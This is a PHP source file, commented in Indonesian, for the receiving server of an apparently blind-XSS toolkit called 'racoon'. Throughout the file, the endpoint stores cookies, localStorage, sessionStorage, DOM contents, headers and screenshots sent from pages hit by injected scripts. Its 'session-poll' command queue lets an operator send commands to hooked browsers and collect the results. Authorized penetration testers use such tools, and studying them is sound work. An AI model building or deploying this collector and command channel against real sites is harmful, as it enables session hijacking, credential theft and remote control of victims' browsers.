<?php
declare(strict_types=1);
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/lib/store.php';
require_once __DIR__ . '/lib/auth.php';
require_once __DIR__ . '/lib/filters.php';
require_once __DIR__ . '/lib/payload-config.php';
require_once __DIR__ . '/lib/report_access.php';
require_once __DIR__ . '/lib/alerts.php';
require_once __DIR__ . '/lib/settings.php';
require_once __DIR__ . '/lib/session-queue.php';

// Batasi laju tulis dari satu sumber supaya endpoint publik tidak bisa
// menumbuhkan store atau memicu alert tanpa batas. true = kena batas.
// Satu file per bucket supaya window yang berbeda tidak saling memangkas.
function beacon_rate_limited(string $bucket, string $key, int $max, int $window): bool
{
    $file = DATA_DIR . '/.' . preg_replace('/[^a-z0-9_-]/i', '', $bucket) . '_rate.json';
    $fp = @fopen($file, 'c+');
    if (!$fp) {
        return false;
    }
    if (!flock($fp, LOCK_EX)) {
        fclose($fp);
        return false;
    }
    $now = time();
    $data = json_decode((string) stream_get_contents($fp), true);
    $data = is_array($data) ? $data : [];
    foreach ($data as $k => $times) {
        $times = array_values(array_filter(
            is_array($times) ? $times : [],
            static fn ($t): bool => is_int($t) && $t > $now - $window
        ));
        if ($times === []) {
            unset($data[$k]);
        } else {
            $data[$k] = $times;
        }
    }
    if (count($data) > 2000) {
        $data = array_slice($data, -2000, null, true);
    }
    $limited = count($data[$key] ?? []) >= $max;
    if (!$limited) {
        $data[$key][] = $now;
    }
    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, (string) json_encode($data));
    fflush($fp);
    flock($fp, LOCK_UN);
    fclose($fp);
    return $limited;
}

if (($_GET['kind'] ?? '') === 'session-poll') {
    header('Content-Type: application/json');
    if (racoon_killswitch_enabled()) {
        echo '{"commands":[]}';
        exit;
    }
    $pollBid = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($_GET['bid'] ?? ''), 0, 32));
    $pollPid = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($_GET['pid'] ?? ''), 0, 32));
    if ($pollBid === '' || $pollPid === '') {
        http_response_code(400);
        echo '{"commands":[]}';
        exit;
    }

    // bid hanya dilayani bila antreannya sudah ada atau merujuk laporan nyata
    // dengan pid yang sama; bid acak tidak membuat file baru.
    $pollKnown = is_file(session_queue_path($pollBid));
    if (!$pollKnown) {
        foreach (reports_store()->all() as $pollReport) {
            if ((string) ($pollReport['bid'] ?? '') === $pollBid
                && (string) ($pollReport['pid'] ?? '') === $pollPid) {
                $pollKnown = true;
                break;
            }
        }
    }
    if (!$pollKnown) {
        echo '{"commands":[]}';
        exit;
    }

    $pollSlot = session_poll_acquire($pollBid);
    if ($pollSlot === null) {
        echo '{"commands":[]}';
        exit;
    }

    if (random_int(1, 20) === 1) {
        session_queue_gc();
    }

    session_queue_update($pollBid, static function (array $q) use ($pollPid): array {
        $q['pid'] = $pollPid;
        $q['last_seen'] = time();
        return $q;
    });

    $commands = [];
    $deadline = time() + 20;
    while (true) {
        $queue = session_queue_read($pollBid);
        if (!empty($queue['commands'])) {
            $taken = [];
            session_queue_update($pollBid, static function (array $q) use (&$taken, $pollPid): array {
                $now = time();
                $taken = $q['commands'];
                $q['commands'] = [];
                $q['pid'] = $pollPid;
                $q['last_seen'] = $now;
                $inFlight = is_array($q['in_flight'] ?? null) ? $q['in_flight'] : [];
                $inFlight = array_filter($inFlight, static fn ($t): bool => is_int($t) && $t > $now - 600);
                foreach ($taken as $cmd) {
                    $id = (string) ($cmd['id'] ?? '');
                    if ($id !== '') {
                        $inFlight[$id] = $now;
                    }
                }
                $q['in_flight'] = $inFlight;
                return $q;
            });
            $commands = $taken;
            if ($commands !== []) {
                break;
            }
            continue;
        }
        if (time() >= $deadline) {
            break;
        }
        sleep(1);
    }
    session_poll_release($pollSlot);
    echo json_encode(['commands' => $commands]);
    exit;
}

// CORS untuk collector JS yang di-load dari domain berbeda (hybrid.spas1.my.id,
// express.spas1.my.id, spas1.my.id → racoon.spas1.my.id). sendBeacon tidak
// butuh preflight, tetapi fetch() fallback memerlukan OPTIONS + header CORS.
$origin = $_SERVER['HTTP_ORIGIN'] ?? '';
$allowedOrigins = [
    'https://hybrid.spas1.my.id',
    'https://express.spas1.my.id',
    'https://spas1.my.id',
    'http://hybrid.spas1.my.id',
    'http://express.spas1.my.id',
    'http://spas1.my.id',
];
if ($origin !== '' && in_array($origin, $allowedOrigins, true)) {
    header('Access-Control-Allow-Origin: ' . $origin);
    header('Access-Control-Allow-Methods: POST, OPTIONS');
    header('Access-Control-Allow-Headers: Content-Type');
    header('Access-Control-Max-Age: 86400');
}

if ((string) ($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'OPTIONS') {
    http_response_code(204);
    exit;
}

if (($_SERVER['REQUEST_METHOD'] ?? 'GET') !== 'POST') {
    http_response_code(405);
    header('Allow: POST');
    header('Access-Control-Allow-Methods: POST, OPTIONS');
    exit;
}

if (racoon_killswitch_enabled()) {
    http_response_code(204);
    exit;
}

// Cek Content-Length dulu lalu baca paling banyak MAX_BODY+1 byte: body besar
// tidak boleh dialokasikan penuh sebelum ditolak (post_max_size 64M).
$contentLength = (int) ($_SERVER['CONTENT_LENGTH'] ?? 0);
if ($contentLength > MAX_BODY) {
    http_response_code(413);
    exit;
}
$raw = file_get_contents('php://input', false, null, 0, MAX_BODY + 1);
if ($raw === false || strlen($raw) > MAX_BODY) {
    http_response_code(413);
    exit;
}

$d = json_decode($raw, true);
if (!is_array($d)) {
    http_response_code(400);
    exit('bad json');
}

$pid = preg_replace('/[^a-z0-9_-]/i', '', substr((string)($d['pid'] ?? ''), 0, 32));
$payload = null;
foreach (payloads_store()->all() as $p) {
    if (($p['slug'] ?? '') === $pid) {
        $payload = $p;
        break;
    }
}
if (!$payload) {
    http_response_code(404);
    exit('unknown payload');
}

$filters = is_array($payload['filters'] ?? null) ? $payload['filters'] : ['allow' => [], 'deny' => []];
$origin = (string)(parse_url((string)($d['url'] ?? ''), PHP_URL_HOST) ?: '');
if ($origin === '' && !empty($_SERVER['HTTP_REFERER'])) {
    $origin = (string)(parse_url((string)$_SERVER['HTTP_REFERER'], PHP_URL_HOST) ?: '');
}
if (!racoon_origin_allowed($filters, $origin)) {
    http_response_code(204);
    exit;
}

$serverConfig = payload_config($payload);
$serverCollect = $serverConfig['collect'];

if ((string) ($d['kind'] ?? '') === 'session-result') {
    $resultBid = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($d['rac_bid'] ?? ($d['bid'] ?? '')), 0, 32));
    $cmdId = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($d['cmd_id'] ?? ''), 0, 64));
    if ($resultBid !== '' && $cmdId !== '') {
        session_queue_result($resultBid, $pid, $cmdId, substr((string) ($d['result'] ?? ''), 0, 200000));
    }
    http_response_code(204);
    exit;
}

if ((string) ($d['kind'] ?? '') === 'attach') {
    $attachToken = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($d['rac_at'] ?? ''), 0, 64));
    $attachField = (string) ($d['field'] ?? '');
    $attachValue = (string) ($d['value'] ?? '');
    if ($attachToken === '' || !in_array($attachField, ['dom', 'screenshot'], true)
        || empty($serverCollect[$attachField])) {
        http_response_code(400);
        exit;
    }
    $matched = false;
    foreach (reports_store()->all() as $existingAttach) {
        if ((string) ($existingAttach['attach_token'] ?? '') === $attachToken && (string) ($existingAttach['pid'] ?? '') === $pid) {
            if ($attachField === 'dom') {
                reports_store()->update((string) $existingAttach['id'], ['dom' => mb_substr($attachValue, 0, MAX_DOM)]);
            } elseif (str_starts_with($attachValue, 'data:image/jpeg;base64,') && strlen($attachValue) <= 450000) {
                reports_store()->update((string) ($existingAttach['id']), ['screenshot' => $attachValue]);
            }
            $matched = true;
            break;
        }
    }
    // Fallback: bila attach_token tidak ditemukan (beacon lama tanpa token),
    // cocokkan dengan report terbaru untuk pid yang sama yang dom-nya masih kosong.
    if (!$matched && $attachField === 'dom') {
        $best = null;
        $bestTime = 0;
        foreach (reports_store()->all() as $r) {
            if ((string) ($r['pid'] ?? '') !== $pid) {
                continue;
            }
            if (!empty((string) ($r['dom'] ?? ''))) {
                continue;
            }
            $t = (int) ($r['created_at'] ?? 0);
            if ($t > $bestTime) {
                $bestTime = $t;
                $best = $r;
            }
        }
        if ($best !== null) {
            reports_store()->update((string) ($best['id'] ?? ''), ['dom' => mb_substr($attachValue, 0, MAX_DOM)]);
        }
    }
    http_response_code(204);
    exit;
}

$str = fn($v, int $max): string => mb_substr((string)$v, 0, $max);

// Batasi jumlah report yang disimpan per payload+sumber; ini juga yang
// membatasi berapa banyak alert yang bisa dipicu dari satu sumber.
$clientIp = client_ip();
if (beacon_rate_limited('beacon', 'report|' . $pid . '|' . $clientIp, 60, 300)) {
    http_response_code(429);
    exit;
}

$test = preg_replace('/[^a-z0-9_-]/i', '', substr((string)($d['test'] ?? $_GET['test'] ?? $_POST['test'] ?? ''), 0, 80)) ?: '';
$bid = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($d['rac_bid'] ?? $d['bid'] ?? ''), 0, 32));
$attachTokenMain = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($d['rac_at'] ?? ''), 0, 64));
    if ($attachTokenMain === '') {
        $attachTokenMain = bin2hex(random_bytes(16));
    }
$kind = substr((string)($d['kind'] ?? $_GET['kind'] ?? ''), 0, 40);
$probe = substr((string)($d['probe'] ?? $_GET['probe'] ?? ''), 0, 80);
$screenshotRaw = $d['screenshot'] ?? null;
$screenshot = (!empty($serverCollect['screenshot']) && is_string($screenshotRaw) && str_starts_with($screenshotRaw, 'data:image/jpeg;base64,') && strlen($screenshotRaw) <= 450000) ? $screenshotRaw : null;

// Konfigurasi payload adalah sumber kebenaran; flag collect dari body klien
// tidak boleh mengaktifkan field yang dimatikan di payload.
$on = static function (string $key) use ($serverCollect): bool {
    return !empty($serverCollect[$key]);
};

$ls = ($on('ls') && is_array($d['ls'] ?? null)) ? $d['ls'] : [];
$ss = ($on('ss') && is_array($d['ss'] ?? null)) ? $d['ss'] : [];

$extra = $d['extra'] ?? null;
$extraJson = ($on('extra') && is_array($extra)) ? json_encode($extra, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE) : '';
if ($on('extra') && strlen($extraJson) > 200000) {
    $extraJson = substr($extraJson, 0, 200000);
}
$dom = $on('dom') ? $str($d['dom'] ?? '', MAX_DOM) : '';
$domError = '';
if (preg_match('/^Error callback:/i', $dom)) {
    // Placeholder dari jalur error callback ezXSS, bukan DOM halaman.
    $domError = $dom;
    $dom = '';
}
$cookies = $on('cookies') ? $str($d['cookies'] ?? '', 2000) : '';
$spider = !empty($serverConfig['spider']);
$persistent = !empty($serverConfig['persistent']);

$headersRaw = $d['headers'] ?? '';
    if (is_array($headersRaw)) {
        $headersRaw = json_encode($headersRaw, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    } elseif (is_object($headersRaw)) {
        $headersRaw = json_encode((array) $headersRaw, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    }
    $headersJson = is_string($headersRaw) ? $headersRaw : '';

        $ownerInfo = report_owner_for_payload($payload);
    $ownerId = $ownerInfo['owner_id'];
    $owner = $ownerInfo['owner'];

    $report = [
        'id'          => bin2hex(random_bytes(8)),
        'pid'         => $pid,
        'owner_id'    => $ownerId,
    'url'         => !empty($serverCollect['url']) ? $str($d['url'] ?? '', 2000) : '',
    'origin'      => !empty($serverCollect['url']) ? $str($d['origin'] ?? parse_url((string)($d['url'] ?? ''), PHP_URL_HOST) ?: '', 2000) : '',
    'referer'     => !empty($serverCollect['referer']) ? $str($d['referer'] ?? '', 2000) : '',
    'ua'          => !empty($serverCollect['ua']) ? $str($d['ua'] ?? ($_SERVER['HTTP_USER_AGENT'] ?? ''), 1000) : '',
    'ip'          => !empty($serverCollect['ip']) ? $str(client_ip(), 64) : '',
    'at'          => date('c'),
    'created_at'  => time(),
    'title'       => $str($d['title'] ?? '', 300),
    'dom'         => $dom,
    'dom_error'   => $domError,
    'ls'          => json_encode($ls, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE),
    'ss'          => json_encode($ss, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE),
    'cookies'     => $cookies,
    'screen'      => $str($d['screen'] ?? '', 32),
    'csp'         => !empty($serverCollect['csp']) ? $str($d['csp'] ?? '', 2000) : '',
    'headers'     => $str($headersJson, 20000),
    'extra'       => $extraJson,
    'screenshot'  => $screenshot,
    'spider'      => $spider,
    'persistent'  => $persistent,
    'kind'        => $kind,
    'probe'       => $probe,
    'test'        => $test,
    'bid'         => $bid,
    'attach_token' => $attachTokenMain,
];

reports_store()->add($report);

if ($owner !== null && !beacon_rate_limited('alert', 'owner|' . (string) ($owner['id'] ?? ''), 1, 60)) {
    try {
        alerts_dispatch($report, $owner);
    } catch (Throwable $e) {
        error_log('beacon alert failed: ' . $e->getMessage());
    }
}

http_response_code(204);